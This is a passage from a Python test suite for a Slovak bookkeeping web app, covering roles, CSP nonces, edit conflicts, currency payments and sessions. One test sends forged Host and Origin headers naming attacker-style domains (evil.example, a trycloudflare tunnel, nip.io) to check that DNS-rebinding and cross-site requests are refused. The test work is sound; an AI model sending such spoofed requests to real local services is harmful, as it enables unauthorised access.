    ans.update(mls_status="RE"); d, e = fv(lines=L(50)), fv(lines=L(50)); C.post(du(d, "/ipostar"), json={}); st(d)
    try:
        admin, s = _with_users({"owner": c, "staff": c, "junior": c, "readonly": c, "accountant": c})
        body = {"kind": "FV", "partner_id": d["partner_id"], "date_issue": "2026-12-10", "date_tax": "2026-12-10", "lines": L(1)}
        for who in ("owner", "staff", "junior", "readonly"):
            res = [[f(x).status_code for f in (lambda x: s[who].post(du(x, "/unpost")), lambda x: s[who].put(u + f"/invoices/{x['id']}", json=body), lambda x: s[who].delete(du(x)), lambda x: s[who].patch(u + f"/entries/{x['entries'][0]['id']}", json={"text": "x"}))] for x in (d, e)]
            assert res[0] == res[1] and min(res[0]) >= 400, (who, res)
        assert s["accountant"].post(du(d, "/unpost")).status_code == 200
    finally:
        _no_users(); _postar_clean()


def test_so5_content_security_policy(monkeypatch):
    """Každá odpoveď nesie Content-Security-Policy; vložený skript stránky má číslo (nonce) platné pre jednu
    odpoveď a hlavička povoľuje práve to číslo; príloha dokladu si necháva vlastné prísnejšie pravidlá. Platí aj na vlastnom počítači.
    DENNIK_CSP: report = hlavička, ktorá len hlási; off = bez hlavičky. Dokumentácia API nič nenačítava z cudzej adresy."""
    import re as _re
    CSP, RO = "content-security-policy", "content-security-policy-report-only"
    monkeypatch.delenv("DENNIK_CSP", raising=False)
    cid = C.post("/api/v1/demo").json()["id"]; A = f"/api/v1/c/{cid}"
    page = C.get("/")
    assert "nonce-" in page.headers[CSP] and 'nonce="' in page.text and CSP in C.get(A + "/lookups").headers       # jeden používateľ na vlastnom počítači
    for k, v in (("x-frame-options", "SAMEORIGIN"), ("x-content-type-options", "nosniff"), ("cross-origin-resource-policy", "same-origin")):
        assert page.headers[k] == v
    assert "strict-transport-security" not in page.headers
    doc = C.post(A + "/inbox?filename=blok.pdf&kind=FP", content=b"%PDF-1.4\n1 0 obj<</Type/Catalog>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF").json()
    did = doc["id"] if "id" in doc else doc["document"]["id"]
    own = C.get(A + f"/documents/{did}/file").headers[CSP]
    assert own.startswith("sandbox")                                                  # príloha mala vlastné pravidlá už predtým
    monkeypatch.setenv("DENNIK_SERVER", "1")
    from app import auth as _auth, db as _db
    assert not _auth.has_users()
    try:
        page = C.get("/"); pol = page.headers[CSP]
        nonce = _re.search(r'<script nonce="([A-Za-z0-9_-]{20,})">window\.BUILD', page.text).group(1)
        assert f"script-src 'self' 'nonce-{nonce}';" in pol and "'unsafe-inline'" not in pol.split("script-src")[1].split(";")[0] and "unsafe-eval" not in pol
        for part in ("default-src 'self'", "style-src-elem 'self'", "style-src-attr 'unsafe-inline'", "object-src 'none'", "base-uri 'none'", "frame-ancestors 'self'", "form-action 'self'", "connect-src 'self'", "frame-src 'self'"):
            assert part in pol, part
        assert page.text.count("<script") == 4 and page.text.count("nonce=") == 1      # tri súbory z vlastnej adresy a jeden vložený skript
        again = _re.search(r'nonce="([^"]+)"', C.get("/").text).group(1)
        assert again != nonce                                                           # číslo sa neopakuje
        for path in ("/api/v1/health", "/api/v1/me", "/static/app.js", "/static/style.css", A + "/lookups", "/docs"):      # aj odmietnuté odpovede (401)
            h = C.get(path).headers
            assert CSP in h and "nonce" not in h[CSP] and "script-src 'self'" in h[CSP], path
        assert CSP in C.post("/api/v1/login", json={"login": "nikto", "password": "zle-heslo-000"}).headers       # zapisujúca vetva
        monkeypatch.setenv("DENNIK_SERVER", "0")                                      # prílohu a dokumentáciu treba vidieť: bez prihlásenia, pravidlá zapnuté ručne
        monkeypatch.setenv("DENNIK_CSP", "on")
        assert C.get(A + f"/documents/{did}/file").headers[CSP] == own                # prílohe ostávajú jej pravidlá
        d = C.get("/docs")
        assert d.status_code == 200 and "<script" not in d.text and "https://" not in d.headers[CSP] and "/api/v1/c/{cid}/journal" in d.text and C.get("/redoc").status_code == 404
        monkeypatch.setenv("DENNIK_CSP", "report")
        page = C.get("/")
        assert CSP not in page.headers and "nonce-" in page.headers[RO] and 'nonce="' in page.text and RO in C.get("/api/v1/health").headers
        monkeypatch.setenv("DENNIK_SERVER", "1"); monkeypatch.setenv("DENNIK_CSP", "off")
        page = C.get("/"); h = C.get("/api/v1/health").headers
        assert CSP not in page.headers and RO not in page.headers and "nonce" not in page.text and CSP not in h and "strict-transport-security" in h
    finally:
        monkeypatch.delenv("DENNIK_SERVER", raising=False); monkeypatch.delenv("DENNIK_CSP", raising=False)
        C.delete(A + f"/documents/{did}")


def test_other_websites_cannot_read_or_write_without_sign_in(monkeypatch):
    """Režim jedného používateľa nemá prihlásenie, preto program odpovedá len na meno tohto počítača (DNS rebinding, verejný tunel) a zápis z cudzej
    stránky odmietne v každom režime. Kľúč API z hlavičky funguje ďalej."""
    from starlette.testclient import TestClient as TC
    cid = C.post("/api/v1/demo").json()["id"]; A = f"/api/v1/c/{cid}"
    L = TC(app, base_url="http://localhost:8765", client=("127.0.0.1", 50000))                  # skutočný prehliadač na tomto počítači
    for host in ("localhost:8765", "127.0.0.1:8765", "[::1]:8765", "LOCALHOST"):
        assert L.get(A + "/journal", headers={"host": host}).status_code == 200, host
    for host in ("evil.example:8765", "localhost.evil.example", "abc.trycloudflare.com", "127.0.0.1.nip.io:8765", ""):
        for path in ("/", "/api/v1/companies", A + "/journal", "/openapi.json"):
            assert L.get(path, headers={"host": host}).status_code == 403, (host, path)
    n = len(C.get("/api/v1/companies").json())
    for h in ({"origin": "https://evil.example"}, {"origin": "null"}, {"origin": "http://localhost:3000"}, {"sec-fetch-site": "cross-site"}, {"sec-fetch-site": "same-site"}):
        assert L.post("/api/v1/demo", headers=h).status_code == 403, h
        assert L.post(A + "/inbox?filename=x.pdf&kind=FP", content=b"%PDF-1.4", headers={**h, "content-type": "text/plain"}).status_code == 403, h
        assert L.delete(A + "/documents/1", headers=h).status_code == 403, h
    assert len(C.get("/api/v1/companies").json()) == n
    assert L.post(A + "/dividends/calc", json={}, headers={"origin": "http://localhost:8765", "sec-fetch-site": "same-origin"}).status_code != 403
    key = C.post("/api/v1/api-keys", json={"name": "skúška", "role": "draft", "company_id": cid}).json()["key"]
    assert L.get(A + "/journal", headers={"host": "dennik.example", "x-api-key": key}).status_code == 200


def test_statement_password_stays_with_those_who_post():
    """Heslo k PDF výpisom vidí len rola, ktorá smie účtovať - ani v zozname účtov, ani v spoločnom zozname /lookups. Klient nevidí poznámky pri partneroch."""
    from app import db
    cid = C.post("/api/v1/companies", json={"name": "Heslo k výpisom s. r. o.", "vat_payer": 0, "year": 2026}).json()["id"]; A = f"/api/v1/c/{cid}"
    assert C.post(A + "/bank-accounts", json={"iban": "SK3112000000198742637541", "account": "221.1", "statement_password": "tajne-heslo-vypisu"}).status_code == 200
    C.post(A + "/partners", json={"name": "Partner s poznámkou", "note": "interná poznámka účtovníka"})
    assert "tajne-heslo-vypisu" in C.get(A + "/lookups").text
    _, who = _with_users({r: cid for r in ("owner", "staff", "readonly", "junior", "accountant")})
    try:
        for role in ("owner", "staff", "readonly", "junior"):
            for path in ("/lookups", "/bank-accounts"):
                t = who[role].get(A + path).text
                assert "tajne-heslo-vypisu" not in t and "has_statement_password" in t, (role, path, t[:200])
        assert "interná poznámka" not in who["owner"].get(A + "/lookups").text and "tajne-heslo-vypisu" in who["accountant"].get(A + "/lookups").text
    finally:
        _no_users()


def test_na8_to_na12_small_audit_items():
    """opravná faktúra nesie deň dodania pôvodnej (poznámka § 85o ods. 22 vo formulári); priebežný výsledok
    za rok bez parametrov odpovie jasnou hláškou, nie chybou 500; rok 2025 má dni pracovného pokoja (lehota DPH za 11/2025 nie je 25. 12.);
    zmazanie účtu, ktorý v rozvrhu nie je, neodpovie „hotovo“; starý doslovný zápis na 311.000 sa pri štarte prepíše na 311 aj v zamknutom období."""
    from app import db, vat
    cid = C.post("/api/v1/companies", json={"name": "NA s. r. o.", "ico": "55555555", "vat_payer": 1, "vat_period": "M", "year": 2026}).json()["id"]; A = f"/api/v1/c/{cid}"
    lines = [{"text": "služba", "qty": 1, "unit": "ks", "price": 100, "vat_code": "V23", "account": "602"}]
    f1 = C.post(A + "/invoices", json={"kind": "FV", "partner": "Odberateľ NA", "date_issue": "2026-12-21", "date_tax": "2026-12-20", "date_due": "2027-01-05", "lines": lines, "post": True}).json()
    cr = C.post(A + "/invoices", json={"kind": "FV", "partner": "Odberateľ NA", "date_issue": "2026-12-28", "date_due": "2027-01-10", "corrects": f1["id"], "post": True,
                                       "lines": [{**lines[0], "qty": -1}]}).json()
    inv = C.get(A + f"/documents/{cr['id']}").json()["meta"]["invoice"]
    assert inv["type"] == "credit" and inv["corrects"]["date_tax"] == "2026-12-20" and inv["corrects"]["date"] == "2026-12-21"

    db.run("UPDATE companies SET year=2025 WHERE id=?", (cid,)); db.commit()
    r = C.get(A + "/reports/interim")
    assert r.status_code == 400 and "2025" in r.json()["detail"] and "dppo.sadzby" in r.json()["detail"], (r.status_code, r.text[:200])
    db.run("UPDATE companies SET year=2026 WHERE id=?", (cid,)); db.commit()
    assert C.get(A + "/reports/interim").status_code == 200
    # 25. 12. 2025 je deň pracovného pokoja, 26. tiež, 27. a 28. víkend -> 29. 12. 2025; 17. 11. 2025 už dňom pracovného pokoja nebol
    assert vat.due_date("2025-11") == "2025-12-29"
    import datetime as _dt
    assert vat.shift_to_workday(_dt.date(2025, 11, 17)).isoformat() == "2025-11-17" and vat.shift_to_workday(_dt.date(2025, 9, 15)).isoformat() == "2025-09-16"
    assert vat.shift_to_workday(_dt.date(2025, 5, 8)).isoformat() == "2025-05-09" and vat.shift_to_workday(_dt.date(2026, 5, 8)).isoformat() == "2026-05-08"
    assert vat.due_date("2026-11") == "2026-12-28" and vat.due_date("2026-12") == "2027-01-25"
    # zmazanie účtu
    r = C.delete(A + "/accounts/311.000"); assert r.status_code == 404 and "311.000" in r.json()["detail"]
    assert C.delete(A + "/accounts/999.123").status_code == 404
    assert C.post(A + "/accounts", json={"number": "311.5", "name": "Odberatelia - skúška"}).status_code == 200 and C.delete(A + "/accounts/311.5").json() == {"ok": True}
    # doslovný zápis 311.000 zo staršej verzie
    n0 = len(C.get(A + "/journal", params={"account": "311.000"}).json())
    db.run("INSERT INTO accounts(company_id, number, name) VALUES (?,?,?)", (cid, "311.000", "Odberatelia"))
    db.run("INSERT INTO entries(company_id, date, text, md, d, amount, status) VALUES (?,?,?,?,?,?,'posted')", (cid, "2026-03-10", "starý zápis", "311.000", "602.000", 50))
    db.run("INSERT INTO entries(company_id, date, text, md, d, amount, status) VALUES (?,?,?,?,?,?,'posted')", (cid, "2026-03-11", "analytika ostáva", "311.100", "602", 60))
    db.run("UPDATE companies SET locked_until='2026-06-30' WHERE id=?", (cid,)); db.commit()
    db.init(); db.commit()
    got = {r["text"]: (r["md"], r["d"]) for r in db.q("SELECT text, md, d FROM entries WHERE company_id=? AND text IN ('starý zápis', 'analytika ostáva')", (cid,))}
    assert got == {"starý zápis": ("311", "602"), "analytika ostáva": ("311.100", "602")}, got
    assert not db.one("SELECT 1 AS x FROM accounts WHERE company_id=? AND number='311.000'", (cid,))
    assert len(C.get(A + "/journal", params={"account": "311.000"}).json()) == n0 + 1          # filter 311.000 = zápisy bez analytiky
    r = C.patch(A + f"/entries/{db.one('SELECT id FROM entries WHERE company_id=? AND text=?', (cid, 'starý zápis'))['id']}", json={"amount": 51})
    assert r.status_code >= 400                                                              # zámok obdobia po štarte znova platí
    db.run("UPDATE companies SET locked_until=NULL WHERE id=?", (cid,)); db.commit()


def test_cc_settings_and_registers_refuse_a_stale_screen():
    """Účtový rozvrh, bankové účty, pokladnice, zámok obdobia, číselné rady a daňové evidencie (strata, minimálna daň, tabuľka I): obrazovka pošle,
    čo ukazovala (X-Seen). Ak to medzitým niekto zmenil, zmena sa odmietne (409) a nič sa nezapíše. Bez hlavičky ide všetko ako doteraz."""
    import urllib.parse as _u
    from app import db
    cid = C.post("/api/v1/companies", json={"name": "Dvaja pri nastaveniach s. r. o.", "ico": "66666666", "year": 2026, "iban": "SK3112000000198742637541"}).json()["id"]; A = f"/api/v1/c/{cid}"
    seen = lambda x: {"x-seen": _u.quote(json.dumps(x, ensure_ascii=False))}
    stale = lambda r: r.status_code == 409 and "conflict" in r.json() and "Nič sa neuložilo" in r.json()["detail"]
    # --- účtový rozvrh: názov analytiky
    assert C.post(A + "/accounts", json={"number": "311.100", "name": "Odberatelia SK"}).status_code == 200
    assert C.patch(A + "/accounts/311.100", json={"name": "Odberatelia tuzemsko"}, headers=seen({"name": "Odberatelia SK"})).status_code == 200
    r = C.patch(A + "/accounts/311.100", json={"name": "Odberatelia moje"}, headers=seen({"name": "Odberatelia SK"}))      # kolega ho medzitým premenoval
    assert stale(r) and db.one("SELECT name FROM accounts WHERE company_id=? AND number='311.100'", (cid,))["name"] == "Odberatelia tuzemsko"
    assert C.patch(A + "/accounts/311", json={"in_chart": True}, headers=seen({"in_chart": False})).status_code == 200       # prázdne v databáze = nezaškrtnuté
    assert stale(C.patch(A + "/accounts/311", json={"in_chart": True}, headers=seen({"in_chart": False})))
    assert stale(C.delete(A + "/accounts/311.100", headers=seen({"name": "Odberatelia SK"})))
    assert C.patch(A + "/accounts/311.100", json={"name": "Bez hlavičky"}).status_code == 200                              # API bez hlavičky ako doteraz
    assert C.delete(A + "/accounts/311.100", headers=seen({"name": "Bez hlavičky"})).status_code == 200
    # --- bankové účty a pokladnice
    b = C.post(A + "/bank-accounts", json={"iban": "SK6807200002891987426353", "account": "221.1", "name": "druhý", "currency": "EUR"}, headers=seen(None))
    assert b.status_code == 200, b.text
    assert stale(C.post(A + "/bank-accounts", json={"iban": "SK68 0720 0002 8919 8742 6353", "account": "221.1", "name": "môj názov"}, headers=seen(None)))      # podľa obrazovky neexistuje, kolega ho už pridal
    assert C.post(A + "/bank-accounts", json={"iban": "SK6807200002891987426353", "account": "221.1", "name": "nový názov"}, headers=seen({"account": "221.1", "currency": "EUR", "name": "druhý"})).status_code == 200
    bid = b.json()["id"]
    assert stale(C.delete(A + f"/bank-accounts/{bid}", headers=seen({"iban": "SK6807200002891987426353", "account": "221.1", "currency": "EUR", "name": "druhý"})))
    assert C.delete(A + f"/bank-accounts/{bid}", headers=seen({"iban": "SK6807200002891987426353", "account": "221.1", "currency": "EUR", "name": "nový názov"})).status_code == 200
    k = C.post(A + "/cash-desks", json={"account": "211.1", "currency": "EUR", "name": "prevádzka"}, headers=seen(None)); assert k.status_code == 200, k.text
    assert stale(C.post(A + "/cash-desks", json={"account": "211.1", "currency": "EUR", "name": "iná"}, headers=seen(None)))
    assert stale(C.delete(A + f"/cash-desks/{k.json()['id']}", headers=seen({"account": "211.1", "currency": "EUR", "name": "stará"})))
    assert C.delete(A + f"/cash-desks/{k.json()['id']}", headers=seen({"account": "211.1", "currency": "EUR", "name": "prevádzka"})).status_code == 200
    # --- zámok obdobia a číselné rady
    assert C.patch(A, json={"locked_until": "2026-03-31"}, headers=seen({"locked_until": None})).status_code == 200
    r = C.patch(A, json={"locked_until": None}, headers=seen({"locked_until": None}))                # obrazovka ukazuje „nezamknuté“, kolega medzitým zamkol
    assert stale(r) and C.get(A + "/lookups").json()["company"]["locked_until"] == "2026-03-31"
    assert C.patch(A, json={"locked_until": "2026-06-30"}, headers=seen({"locked_until": "2026-03-31"})).status_code == 200
    ser = {"FV": {"pattern": "FVRRRR####", "start": 1}}
    assert C.patch(A, json={"series": ser}, headers=seen({"series": None})).status_code == 200
    now = C.get(A + "/lookups").json()["company"]["series"]
    assert stale(C.patch(A, json={"series": {"FV": {"pattern": "RRRR####", "start": 5}}}, headers=seen({"series": None})))
    assert C.patch(A, json={"series": {"FV": {"pattern": "RRRR####", "start": 5}}}, headers=seen({"series": now})).status_code == 200
    assert C.patch(A, json={"name": "Dvaja pri nastaveniach, s. r. o."}, headers=seen({"locked_until": None})).status_code == 200      # iné polia firmy hlavička nezastaví
    assert C.patch(A, json={"locked_until": None}).status_code == 200
    # --- evidencia strát, minimálnej dane, tabuľka I
    assert C.post(A + "/tax-losses", json={"year": 2024, "amount": 1000}, headers=seen(None)).status_code == 200
    assert stale(C.post(A + "/tax-losses", json={"year": 2024, "amount": 700}, headers=seen(None)))          # dvaja naraz zapisujú ten istý rok
    assert C.post(A + "/tax-losses", json={"year": 2024, "amount": 1200, "used_prior": 100}, headers=seen({"amount": 1000, "used_prior": 0})).status_code == 200
    assert stale(C.delete(A + "/tax-losses/2024", headers=seen({"amount": 1000, "used_prior": 0})))
    assert [l["amount"] for l in C.get(A + "/tax-losses").json()] == [1200] if C.get(A + "/tax-losses").status_code == 200 else db.one("SELECT amount FROM tax_losses WHERE company_id=? AND year=2024", (cid,))["amount"] == 1200
    assert C.delete(A + "/tax-losses/2024", headers=seen({"amount": 1200, "used_prior": 100})).status_code == 200
    assert C.post(A + "/min-tax", json={"year": 2025, "amount": 340}, headers=seen(None)).status_code == 200
    assert stale(C.post(A + "/min-tax", json={"year": 2025, "amount": 960}, headers=seen(None))) and stale(C.delete(A + "/min-tax/2025", headers=seen({"amount": 960, "used_prior": 0})))
    assert C.delete(A + "/min-tax/2025", headers=seen({"amount": "340", "used_prior": 0})).status_code == 200                 # číslo ako text je tá istá hodnota
    rows = C.post(A + "/related-tx", json={"kind": "16", "amount": -500, "name": "Materská GmbH", "country": "040"}).json()["rows"]; rid = rows[0]["id"]
    row = {"kind": "16", "amount": -500, "name": "Materská GmbH", "country": "040"}
    assert C.post(A + "/related-tx", json={"id": rid, "kind": "16", "amount": -600, "name": "Materská GmbH", "country": "040"}, headers=seen(row)).status_code == 200
    assert stale(C.post(A + "/related-tx", json={"id": rid, "kind": "10", "amount": -500, "name": "Materská GmbH"}, headers=seen(row))) and stale(C.delete(A + f"/related-tx/{rid}", headers=seen(row)))
    other = C.post("/api/v1/companies", json={"name": "Cudzia s. r. o.", "ico": "66666667", "year": 2026}).json()["id"]
    assert C.post(f"/api/v1/c/{other}/related-tx", json={"id": rid, "kind": "16", "amount": 1, "name": "Ukradnutý riadok"}).status_code == 404      # riadok inej firmy sa cez id neprepíše
    assert db.one("SELECT company_id, amount FROM related_tx WHERE id=?", (rid,)) == {"company_id": cid, "amount": -600}
    assert C.delete(A + f"/related-tx/{rid}", headers=seen({**row, "amount": -600})).status_code == 200
    acts = {(r["obj"], r["action"]) for r in db.q("SELECT obj, action FROM audit WHERE company_id=?", (cid,))}
    assert {("tax_loss", "save"), ("tax_loss", "delete"), ("min_tax", "save"), ("min_tax", "delete"), ("related_tx", "create"), ("related_tx", "update"), ("related_tx", "delete")} <= acts


def test_cc5_second_payment_in_a_foreign_currency_asks():
    """v cudzej mene: druhá platba faktúry v USD sa posudzuje v USD (suma v mene), nie v eurách - kurz pri úhrade je iný ako pri faktúre.
    Čiastočné úhrady sa nepýtajú; kurzový rozdiel sa do úhrad neráta; kde sú na symbole riadky v rôznych menách, program sa nepýta."""
    c = C.post("/api/v1/companies", json={"name": "Dve platby USD", "year": 2026}).json()["id"]; u = f"/api/v1/c/{c}"
    p = C.post(u + "/partners", json={"name": "Dodávateľ Inc."}).json()["id"]
    for d, r in (("2026-11-09", 1.25), ("2026-11-19", 1.10), ("2026-11-24", 1.00)):
        C.post("/api/v1/fx/rates", json={"date": d, "currency": "USD", "rate": r})
    inv = C.post(u + "/entries", json={"date": "2026-11-10", "md": "518", "d": "321", "currency": "USD", "fc_amount": 500, "partner_id": p, "ref": "US77", "text": "Služby USD"}).json()
    assert inv["amount"] == 400 and inv["currency"] == "USD"
    pay = lambda fc, day="2026-11-20", **k: C.post(u + "/entries", json={"date": day, "md": "321", "d": "221", "currency": "USD", "fc_amount": fc, "partner_id": p, "ref": "US77", "text": "úhrada", **k}).json()
    a = pay(200); b = pay(300)
    assert "id" in a and "id" in b                                      # dve čiastočné úhrady spolu 500 USD: bez otázky, hoci v eurách (181,82 + 272,73) presahujú 400
    q = pay(500, "2026-11-25")
    assert "needs_confirm" in q and "500.00 z 500.00 USD" in q["needs_confirm"] and "500.00 USD" in q["needs_confirm"] and "US77" in q["needs_confirm"], q
    q = pay(1)
    assert "needs_confirm" in q and "o 1.00 USD" in q["needs_confirm"]
    assert "id" in pay(1, force=True)
    # zmena spárovania existujúceho riadka (PATCH) sa pýta rovnako
    x = C.post(u + "/entries", json={"date": "2026-11-25", "md": "395", "d": "221", "currency": "USD", "fc_amount": 50, "text": "nespárovaná"}).json()
    r = C.patch(u + f"/entries/{x['id']}", json={"md": "321", "partner_id": p, "ref": "US77"}).json()
    assert "needs_confirm" in r and "USD" in r["needs_confirm"]
    # riadky v rôznych menách na jednom symbole: program sa nepýta
    C.post(u + "/entries", json={"date": "2026-11-10", "md": "518", "d": "321", "amount": 100, "partner_id": p, "ref": "MIX1", "text": "faktúra v EUR"})
    C.post(u + "/entries", json={"date": "2026-11-20", "md": "321", "d": "221", "amount": 100, "partner_id": p, "ref": "MIX1", "text": "úhrada EUR"})
    assert "id" in C.post(u + "/entries", json={"date": "2026-11-20", "md": "321", "d": "221", "currency": "USD", "fc_amount": 100, "partner_id": p, "ref": "MIX1", "text": "úhrada USD"}).json()


def test_cc15_to_cc20_session_ledger_lookups_small_file_second_approval(monkeypatch):
    """zápis prihláseného predĺži reláciu (najviac raz za deň, najdlhšie 90 dní od prihlásenia), čítanie nie. pohyby účtu s limit=N
    vrátia posledných N riadkov, obraty za celé obdobie a zostatok pred prvým vráteným; klient z riadka nedostane viac než v denníku.
    hľadanie podľa IČO skončí v časovom limite, aj keď register neodpovedá. ten istý malý súbor pod tým istým menom sa druhý raz
    odmietne. druhé schválenie nezapíše druhý záznam a povie, kto doklad zaúčtoval."""
    import time as _time
    from app import auth, db, registers
    c = C.post("/api/v1/companies", json={"name": "Drobnosti CC s. r. o.", "year": 2026, "ico": "33334444"}).json()["id"]; u = f"/api/v1/c/{c}"
    try:
        admin, s = _with_users({"accountant": c, "owner": c}); acc = s["accountant"]
        # ----------------
        tok = acc.cookies.get(auth.COOKIE); h = auth._h(tok)
        exp = lambda: db.one("SELECT expires FROM sessions WHERE token=?", (h,))["expires"]
        first = exp()
        r = acc.post(u + "/partners", json={"name": "Prvý zápis"}); assert r.status_code == 200 and "set-cookie" not in r.headers and exp() == first      # čerstvá relácia sa nepredlžuje
        db.run("UPDATE sessions SET expires=? WHERE token=?", (auth._at(3 * 1440), h)); db.commit(); short = exp()
        assert acc.get(u + "/lookups").status_code == 200 and exp() == short                                  # čítanie nič nezapisuje
        assert acc.post(u + "/partners", json={}).status_code >= 400 and exp() == short                       # odmietnutý zápis tiež nie
        r = acc.post(u + "/partners", json={"name": "Druhý zápis"})
        assert r.status_code == 200 and exp() > auth._at(13 * 1440) and auth.COOKIE + "=" + tok in r.headers["set-cookie"] and "max-age=1209600" in r.headers["set-cookie"].lower()
        db.run("UPDATE sessions SET expires=?, created_at=datetime('now', '-91 days') WHERE token=?", (auth._at(3 * 1440), h)); db.commit(); short = exp()
        assert acc.post(u + "/partners", json={"name": "Po 90 dňoch"}).status_code == 200 and exp() == short     # najdlhšie 90 dní od prihlásenia
        db.run("UPDATE sessions SET expires=?, created_at=CURRENT_TIMESTAMP WHERE token=?", (auth._at(3 * 1440), h)); db.commit()
        out = acc.post("/api/v1/logout"); assert out.status_code == 200 and not db.one("SELECT 1 AS x FROM sessions WHERE token=?", (h,))      # odhlásenie reláciu nepredĺži ani nevráti cookie
        assert all(not v.startswith(auth.COOKIE + "=" + tok) for k, v in out.headers.items() if k.lower() == "set-cookie")
        # ----------------
        for i in range(1, 8):
            admin.post(u + "/entries", json={"date": f"2026-0{i}-10", "md": "321" if i % 2 else "518", "d": "221" if i % 2 else "321", "amount": 10 * i, "text": f"riadok {i}"})
        full = admin.get(u + "/reports/account/321").json(); part = admin.get(u + "/reports/account/321?limit=3").json()
        assert full["count"] == 7 == len(full["rows"]) and full["carried"] == full["ps"] and len(part["rows"]) == 3 and part["count"] == 7
        assert part["rows"] == full["rows"][-3:] and part["carried"] == full["rows"][3]["running"] and (part["md"], part["d"], part["ks"]) == (full["md"], full["d"], full["ks"])
        assert "created_by" in full["rows"][0] and admin.get(u + "/reports/account/321?limit=100").json()["rows"] == full["rows"]
        own = s["owner"]; assert own.get(u + "/reports/account/321").status_code == 403                       # bez prepínača kníh klient pohyby nevidí
        admin.patch(u, json={"client_books": 1})
        row = own.get(u + "/reports/account/321?limit=2").json()["rows"][0]
        assert {"date", "md", "d", "amount", "text", "running", "turn_md", "turn_d", "counter"} <= set(row) and not {"created_by", "vat_code", "pp", "op", "posted_by"} & set(row), sorted(row)
        # ----------------
        monkeypatch.setattr(registers, "WAIT_S", 0.4); monkeypatch.setattr(registers, "rpo", lambda ico: (_time.sleep(3), {"error": "neskoro"})[1])
        monkeypatch.setattr(registers, "ruz", lambda ico: {"error": "Register účtovných závierok nedostupný: x"})
        t = _time.time(); r = registers.by_ico("12345678")
        assert _time.time() - t < 1.5 and "neodpovedal včas" in r["error"], r
        # ----------------
        tiny = "malý doklad pod 2 kB".encode()
        d1 = admin.post(u + "/inbox?filename=blok.txt&kind=FP", content=tiny); assert d1.status_code == 200
        d2 = admin.post(u + "/inbox?filename=blok.txt&kind=FP", content=tiny); assert d2.status_code == 400 and "už v dokladoch je" in d2.json()["detail"]
        assert admin.post(u + "/inbox?filename=iny-blok.txt&kind=FP", content=tiny).status_code == 200      # rovnaký obsah pod iným menom ostáva dovolený
        # ----------------
        doc = admin.post(u + "/documents", json={"kind": "ID", "date_issue": "2026-12-10", "text": "interný", "entries": [{"md": "518", "d": "321", "amount": 40}]}).json()
        if doc.get("status") != "proposed":
            e = admin.post(u + "/entries", json={"date": "2026-12-10", "md": "518", "d": "321", "amount": 40, "text": "návrh", "status": "draft"}).json(); did = e["doc_id"]
        else:
            did = doc["id"]
        posts = lambda: db.one("SELECT count(*) AS n FROM audit WHERE company_id=? AND obj='document' AND obj_id=? AND action='post'", (c, did))["n"]
        p1 = admin.post(u + f"/documents/{did}/post", json={}); assert p1.status_code == 200 and p1.json()["status"] == "posted" and posts() == 1
        p2 = admin.post(u + f"/documents/{did}/post", json={}); assert p2.status_code == 200 and posts() == 1          # dvojklik toho istého človeka: bez chyby, bez druhého záznamu
        db.run("UPDATE documents SET posted_at=datetime('now', '-5 minutes') WHERE id=?", (did,)); db.commit()
        p3 = admin.post(u + f"/documents/{did}/post", json={})
        assert p3.status_code == 409 and "už zaúčtoval(a) Správca" in p3.json()["detail"] and posts() == 1, p3.text
    finally:
        _no_users()


def test_client_journal_row_says_what_the_client_may_open():
    """Denník pre klienta: riadok nesie len dohodnuté polia a dve značky pre odkaz na obrazovke - has_pdf (faktúra vystavená v programe) a has_file
    (doklad s prílohou, ktorý klient smie otvoriť). Výpis, mzdy ani interný doklad odkaz nemajú, aj keď prílohu majú."""
    c = C.post("/api/v1/companies", json={"name": "Denník klienta s. r. o.", "year": 2026, "ico": "44445555", "vat_payer": 1, "ic_dph": "SK2099999999", "iban": "SK3112000000198742637541"}).json()["id"]; u = f"/api/v1/c/{c}"
    try:
        admin, s = _with_users({"owner": c, "staff": c}); own = s["owner"]
        admin.patch(u, json={"client_books": 1})
        inv = admin.post(u + "/invoices", json={"kind": "FV", "partner": "Odberateľ", "date_issue": "2026-12-10", "date_tax": "2026-12-10", "date_due": "2026-12-24", "post": True,
                                                "lines": [{"text": "služba", "qty": 1, "unit": "ks", "price": 100, "vat_code": "V23", "account": "602"}]}).json()
        plain = admin.post(u + "/documents", json={"kind": "FV", "partner": "Odberateľ", "ext_number": "900", "vs": "900", "date_issue": "2026-12-11", "lines": [{"account": "602", "base": 50}], "post": True}).json()
        fp = admin.post(u + "/inbox?filename=prijata.xml&kind=FP", content=(ROOT / "sample" / "peppol_faktura_prijata.xml").read_bytes()).json()
        fpid = fp.get("id") or fp["doc_id"]; assert admin.post(u + f"/documents/{fpid}/post", json={"force": True}).status_code == 200
        idd = admin.post(u + "/entries", json={"date": "2026-12-12", "md": "548", "d": "379", "amount": 5, "text": "interný"}).json()["doc_id"]
        from app import db
        db.run("UPDATE documents SET file_name='interny.pdf', file_path='x' WHERE id=?", (idd,)); db.commit()      # príloha na doklade, ktorý klient neotvára
        rows = own.get(u + "/journal").json(); by = lambda did: [r for r in rows if r["doc_id"] == did][0]
        assert set(rows[0]) == set(_main_journal_client()) | {"has_file", "has_pdf"}
        assert by(inv["id"])["has_pdf"] is True and by(plain["id"])["has_pdf"] is False and by(fpid) == {**by(fpid), "has_file": True, "has_pdf": False}
        assert by(idd)["has_file"] is False and own.get(u + f"/documents/{idd}/file").status_code in (403, 404)
        assert own.get(u + f"/documents/{inv['id']}/invoice.pdf").status_code == 200 and own.get(u + f"/documents/{fpid}/file").status_code == 200
        assert s["staff"].get(u + "/journal").status_code == 403
        assert "has_pdf" not in admin.get(u + "/journal").json()[0] and "created_by" in admin.get(u + "/journal").json()[0]      # kancelária dostáva celý riadok ako doteraz
        # hlavná kniha pre klienta: pohyby účtu nesú to isté čo riadok denníka, obraty riadka a tie isté dve značky; predvaha len čísla účtov
        led = own.get(u + "/reports/account/311").json(); lby = lambda did: [r for r in led["rows"] if r["doc_id"] == did][0]
        assert set(led["rows"][0]) == set(_main_journal_client()) | {"turn_md", "turn_d", "counter", "running", "has_file", "has_pdf"}
        assert lby(inv["id"])["has_pdf"] is True and lby(plain["id"])["has_pdf"] is False and led["ks"] == round(led["ps"] + led["md"] - led["d"], 2)
        assert own.get(u + "/reports/account/321").json()["rows"][0]["has_file"] is True and own.get(u + "/reports/account/548").json()["rows"][0]["has_file"] is False
        tb = own.get(u + "/reports/trial-balance?groups=1").json()
        assert {"account", "name", "ps", "md", "d", "ks"} <= set(tb["rows"][0]) and abs(tb["check"]["sum_md"] - tb["check"]["sum_d"]) < 0.01
